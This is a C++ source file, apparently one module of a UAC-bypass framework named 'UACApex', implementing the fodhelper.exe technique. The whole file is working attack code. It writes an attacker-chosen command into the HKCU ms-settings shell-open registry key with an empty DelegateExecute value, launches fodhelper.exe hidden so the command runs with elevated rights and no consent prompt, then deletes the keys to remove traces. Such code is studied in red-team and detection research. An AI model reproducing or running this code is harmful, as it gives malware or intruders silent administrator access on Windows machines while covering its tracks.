#include "../../include/techniques/fodhelper.h"
#include <windows.h>
#include <shlwapi.h>

#pragma comment(lib, "shlwapi.lib")

namespace UACApex {

bool FodhelperTechnique::can_execute(const ExecutionContext& ctx) const {
    // Requires Windows 10/11 (build >= 10240) and non-elevated medium integrity
    OSVERSIONINFOEXW osvi = { sizeof(osvi) };
    typedef LONG (WINAPI *RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
    auto RtlGetVersion = (RtlGetVersionPtr)
        GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
    if (RtlGetVersion) {
        RTL_OSVERSIONINFOW v = { sizeof(v) };
        if (RtlGetVersion(&v) == 0 && v.dwBuildNumber < 10240)
            return false;
    }

    // Must not already be elevated
    HANDLE token = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION elev = {};
        DWORD sz = sizeof(elev);
        GetTokenInformation(token, TokenElevation, &elev, sz, &sz);
        CloseHandle(token);
        if (elev.TokenIsElevated) return false; // Already elevated
    }

    (void)ctx;
    return true;
}

ExecutionResult FodhelperTechnique::execute(const ExecutionContext& ctx) {
    ExecutionResult result;
    result.success = false;

    // Build command string
    std::wstring cmd = ctx.target_command;
    if (!ctx.arguments.empty()) {
        for (auto& arg : ctx.arguments) { cmd += L" "; cmd += arg; }
    }

    // Step 1: Write registry payload
    if (!write_payload(cmd)) {
        result.error_message = "Failed to write registry payload";
        throw TechniqueFailedException(result.error_message);
    }
    result.artifacts_created.push_back(
        "HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command");

    // Step 2: Launch fodhelper.exe (triggers auto-elevation)
    if (!launch_fodhelper()) {
        delete_payload();
        result.error_message = "Failed to launch fodhelper.exe";
        throw TechniqueFailedException(result.error_message);
    }

    // Step 3: Wait for elevated process
    Sleep(1500);

    // Step 4: Cleanup
    delete_payload();
    result.artifacts_cleaned = result.artifacts_created;
    result.artifacts_created.clear();

    result.success = true;
    result.technique_used = name();
    result.exit_code = 0;
    return result;
}

bool FodhelperTechnique::write_payload(const std::wstring& cmd) const {
    HKEY hKey = NULL;
    LONG ret = RegCreateKeyExW(HKEY_CURRENT_USER, REG_KEY,
        0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL);
    if (ret != ERROR_SUCCESS) return false;

    // Set default value (command to run)
    ret = RegSetValueExW(hKey, L"", 0, REG_SZ,
        (const BYTE*)cmd.c_str(),
        (DWORD)((cmd.size() + 1) * sizeof(wchar_t)));

    // Set DelegateExecute (required for auto-elevation trigger)
    if (ret == ERROR_SUCCESS) {
        ret = RegSetValueExW(hKey, L"DelegateExecute", 0, REG_SZ,
            (const BYTE*)L"", sizeof(wchar_t));
    }

    RegCloseKey(hKey);
    return (ret == ERROR_SUCCESS);
}

bool FodhelperTechnique::launch_fodhelper() const {
    wchar_t system32[MAX_PATH];
    GetSystemDirectoryW(system32, MAX_PATH);

    std::wstring fodhelper = std::wstring(system32) + L"\\fodhelper.exe";

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    BOOL ok = CreateProcessW(fodhelper.c_str(), NULL, NULL, NULL,
        FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    if (ok) {
        WaitForSingleObject(pi.hProcess, 3000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    return (ok == TRUE);
}

bool FodhelperTechnique::delete_payload() const {
    RegDeleteTreeW(HKEY_CURRENT_USER, REG_KEY);
    // Also delete parent key if empty
    RegDeleteKeyW(HKEY_CURRENT_USER,
        L"Software\\Classes\\ms-settings\\Shell\\Open");
    RegDeleteKeyW(HKEY_CURRENT_USER,
        L"Software\\Classes\\ms-settings\\Shell");
    RegDeleteKeyW(HKEY_CURRENT_USER,
        L"Software\\Classes\\ms-settings");
    return true;
}

void FodhelperTechnique::cleanup() {
    delete_payload();
}

} // namespace UACApex
